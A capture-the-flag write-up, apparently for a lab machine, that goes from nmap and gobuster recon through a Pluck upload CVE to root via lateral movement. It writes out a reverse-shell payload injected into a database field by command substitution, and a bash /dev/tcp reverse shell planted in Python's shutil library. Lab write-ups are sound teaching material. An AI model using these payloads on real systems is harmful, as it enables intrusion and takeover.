Recon:

	nmap -sC -sV $VMIP:
		It showed 2 open ports
		22: SSH
		80: HTTP

Enumeration:

	I check the website on port 80, it shows the default apache page, so we go 
	directory busting with GOBUSTER.
	it shows us an /app page, so we check it, at the bottom of the page is an 
	admin button which leads to a login page, we try the common passwords, 
	the password is ironically, password.
	we know the website is using pluck, so we head to the files management, pluck
	has a known vulnerability (CVE-2020-29607) which lets us upload phar, 
	reverse shell codes, we do that and head into our first shell, 
	www-data

Lateral Movement:

	We check for users on the device:
	cat /etc/passwd |grep 'bash'
	we notice 3, lucien, death, morpheus
	after some enum again, we notice some files in the /opt directory, which
	is the directory for installations and add-ons not included in the base 
	installation, we notice test.py and GetDreams.py
	we check the files and in test.py we notice a password
	we use ssh and the password which is for user lucien to get in, after doing so
	we check our permissions with sudo -l
	we can run GetDreams.py (in death's home directory) and python3 but we cant
	read the one in deaths directory but we did see it in /opt so we check it out
	we notice it connects to a database and prints a certain output using this:
	command = f"echo {dreamer} + {dream}"
	we can abuse this by doing something called command substituition which is 
	a mechanism that allows the output of a command or commands to replace 
	the command itself. When a command is enclosed within $(), Bash executes 
	the command and substitutes its standard output in place
	for example echo "$(id)" would print echo the result of the id command instead
	so that leaves us with one problem, we dont have the database credentials so we
	go back to enumeration, after checking luciens, bash history we notice he 
	connected to the mysql database with the credentials so we use that to get in
	INSERT INTO dreams (dreamer, dream) VALUES ('Nightmare', '$(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc IP 4444 >/tmp/f)');
	we use this in the databse to inject our code
	which basically gives us access to death's shell if we set up a nc on 4444
	if we run the GetDreams.py from lucien, so we do that
	next step as death
	per usual enumeraton, using this command:
	find / -type f -not -path "/proc/*" -not -path "/sys/*" -not -path "/home/death/*" -writable 2>/dev/null
	we can find what files the user can write to, we notice the user can write to 
	shutil library, but we havent found how to abuse that yet so we keep 
	enumerating, using pspy64 we look at running processes, one of them is 
	restore.py which the user morpheus is running, we read the file, and woala
	its using the shutil library, so if we write malicious code in the shutil lib
	it will execute after sometime because restore.py gets ran by morpheus, so we 
	write a python code that will give us a reverse bash, per usual:
	echo "import os;os.system(\"bash -c 'bash -i >& /dev/tcp/IP/4444 0>&1'\")" > /usr/lib/python3.8/shutil.py
	now we set up a nc listener again on port 4444 and this time we will get in as
	morpheus, we check our permissions with sudo -l again, and see that we can run
	anything as anyone so we just do sudo su and become root, DONE.